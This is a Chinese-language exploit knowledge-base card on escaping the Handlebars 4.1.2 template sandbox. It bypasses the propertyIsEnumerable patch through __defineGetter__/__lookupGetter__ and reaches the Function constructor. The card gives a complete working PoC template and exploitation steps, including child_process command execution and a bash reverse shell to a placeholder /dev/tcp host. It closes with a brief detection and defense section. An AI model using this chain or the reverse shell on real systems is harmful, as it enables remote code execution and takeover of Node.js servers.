---
id: web-nodejs-ssti-handlebars-with-lookupgetter-function-constructor-escape
title: Handlebars 4.1.2 模板沙箱逃逸：with helper 调函数 + __defineGetter__/__lookupGetter__ 绕过 propertyIsEnumerable 补丁取得 Function 构造器执行任意 JS
type: scenario
domain: web
path: web/nodejs/ssti
technique: handlebars-with-helper-lookupgetter-function-constructor-escape
tags:
- nodejs
- handlebars
- ssti
- sandbox-escape
- template-injection
- function-constructor
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: Handlebars 4.1.2（原文标题与利用版本）
verification:
  verified_by: verifier-V1272
  verified_at: '2026-12-14T20:48:01+08:00'
  notes: 已对照原文与图01/02核对：完整 exploit 模板（with "<js>"→split 构造 payload、__defineGetter__ undefined=valueOf、with __lookupGetter__、this.bind(this.bind 1) 覆盖 propertyIsEnumerable、this.constructor 取 Function、ctor.apply 编译、{{{{hax}}}} 触发）与卡中 PoC 逐行一致；原文标题明确 Handlebars 4.1.2，affected_versions 按原文保留；NPM Advisory 755 补丁绕过背景与卡中原理一致；dedup 最接近候选为 AST 注入类（不同机制），非同链；PoC 未本机复跑。
url: /docs/web/nodejs/ssti/web-nodejs-ssti-handlebars-with-lookupgetter-function-constructor-escape/
draft: false
kb_aliases:
- Handlebars 沙箱逃逸
- handlebars propertyIsEnumerable 绕过
- __lookupGetter__ 取 Function
- with helper 调用函数
- handlebars 4.1.2 命令执行
- NPM Advisory 755 补丁绕过
---

## 一句话结论

Handlebars 4.1.2 针对原型污染（NPM Advisory 755）的缓解措施是禁止访问不可枚举属性，但模板中的 `with` helper 会把传入的函数无参调用并用返回值作为上下文，配合 `__defineGetter__` 把 `"undefined"` 属性的 getter 设为 `valueOf`，可让 `{{#with __lookupGetter__}}` 把上下文切成函数对象；随后用 `this.bind(this.bind 1)` 把 `propertyIsEnumerable` 覆盖为恒返回 1 的函数绕过补丁，再用 `this.constructor` 取到 `Function` 构造器，`Function.apply` 编译攻击者字符串并作为 getter 触发执行，实现模板注入到任意 JS/命令执行。

## 原理

- **攻击前提是模板注入**：应用把用户输入当模板交给 `Handlebars.compile/render`；Handlebars 编译成 JS 函数执行，并依赖“沙箱”限制模板可访问的属性与方法。
- **with helper 的函数调用语义**：模板里的 `{{#with something}}` 编译为 `with(...)`；若 `something` 是函数，Handlebars 会先无参调用它、用返回值作为上下文，而不是把函数本身当上下文。原文代码 `{{#with __lookupGetter__}}` 实际调用 `context.__lookupGetter__()`。
- **`__lookupGetter__` 无参等价查 "undefined"**：不传参数时变量为 `undefined`，转字符串后等同于 `__lookupGetter__("undefined")`；先用 `{{__defineGetter__ "undefined" valueOf}}` 给当前上下文定义 `"undefined"` 的 getter 返回 `valueOf`，于是 `__lookupGetter__()` 返回 `valueOf` 这个函数，上下文被切成函数对象。
- **绕过 propertyIsEnumerable 补丁**：补丁通过 `propertyIsEnumerable` 判断属性是否可枚举来拦截对 `constructor` 等属性的访问。在函数上下文里执行 `{{__defineGetter__ "propertyIsEnumerable" (this.bind (this.bind 1))}}`，等价于把 `valueOf.propertyIsEnumerable` 定义为一个恒返回 `1`（truthy）的绑定函数，使后续所有属性访问都通过枚举检查。
- **取 Function 构造器**：再执行 `{{__defineGetter__ "undefined" this.constructor}}`，把 `"undefined"` 的 getter 指向当前函数对象的 `constructor`（即 `Function`）；`{{#with __lookupGetter__ as |ctor|}}` 再次触发 `__lookupGetter__()`，上下文变成 `Function` 构造器。
- **编译并执行 payload**：`{{__defineGetter__ "hax" (ctor.apply ctor payload)}}` 调用 `Function.apply(Function, payload)`，把攻击者字符串编译成函数并设为 `hax` 属性的 getter；`{{{{hax}}}}` 读取该属性即触发 getter 执行函数体。payload 由模板前部 `{{#with "<js代码>"}}{{#with (split "🐷" 1) as |payload|}}` 构造为单元素数组，恰好作为 `Function` 的参数列表。
- **为什么能执行命令**：payload 在 Node.js 进程内运行，可直接 `process.env`、`require`、`process.binding("spawn_sync")` 等派生进程，完成 RCE。

## 触发条件

- 应用将用户可控输入作为 Handlebars 模板编译/渲染（SSTI），且没有在编译前做模板白名单或沙箱隔离。
- Handlebars 版本为 4.1.2（含 Advisory 755 的原型污染缓解但未修复本逃逸），模板 helper 未额外限制 `__defineGetter__`/`__lookupGetter__`/`constructor`。
- 运行环境为 Node.js（执行系统命令需要 `require`/`process` 等 Node API；仅执行任意 JS 时浏览器环境同样成立）。

## 利用步骤

1. 确认模板注入点：提交 `{{7*7}}` 观察是否渲染为 49，确认 Handlebars 模板被服务端编译执行。
2. 用无害 payload 验证逃逸链：把 payload 设为 `console.log(JSON.stringify(process.env,null,2))`，套入下方模板，观察环境变量是否回显。
3. 替换 payload 为命令执行：如 `require("child_process").execSync("id").toString()`，或按原文注释用 `process.binding("spawn_sync")` 构造参数派生进程。
4. 需要反弹 shell 时把 payload 换成 `require("child_process").exec("bash -i >& /dev/tcp/<ip>/<port> 0>&1")`。
5. 若目标对 `{{#with}}` 或 helper 有过滤，按版本差异调整 getter 名称与嵌套层数。

## PoC

```handlebars
{{! payload 为要执行的 JS 代码字符串 }}
{{#with "console.log(JSON.stringify(process.env,null,2))" }}
{{#with (split "🐷" 1) as |payload|}}
{{__defineGetter__ "undefined" valueOf }}
{{#with __lookupGetter__ }}
{{__defineGetter__ "propertyIsEnumerable" (this.bind (this.bind 1)) }}
{{__defineGetter__ "undefined" this.constructor}}
{{#with __lookupGetter__ as |ctor| }}
{{__defineGetter__ "hax" (ctor.apply ctor payload)}}
{{{{hax}}}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

## 变体与关联

- 与 Handlebars AST 注入不同：AST 注入利用 `Handlebars.compile` 接受对象 AST、`NumberLiteral.value` 被拼进生成代码；本卡利用的是模板运行期 helper 语义与属性 getter 的沙箱逃逸，不依赖对象类型混淆。
- 同类模板引擎逃逸：Pug/Nunjucks 等通过 `constructor`/`Function` 取构造器执行 JS，见 web/nodejs/ssti 下相关卡。
- 边界：模板输入被白名单/预编译固定、Handlebars 升级到修复版本、模板在 isolated-vm 等隔离环境渲染、或 `__defineGetter__`/`__lookupGetter__` 被禁用时失效。

## 检测与防御

- 检测：模板输入中出现 `__defineGetter__`、`__lookupGetter__`、`propertyIsEnumerable`、`constructor`、`{{#with` 嵌套与 `split` 等组合特征；渲染日志出现异常属性访问或 `Function` 相关报错。
- 防御：不要把用户输入当模板编译（模板白名单/预编译）；升级 Handlebars 到修复版本；在沙箱（isolated-vm/vm2 限制）中渲染不可信模板；禁用/过滤 `__defineGetter__`、`__lookupGetter__`、`constructor` 等危险属性名；Node 进程最小权限并限制子进程创建。
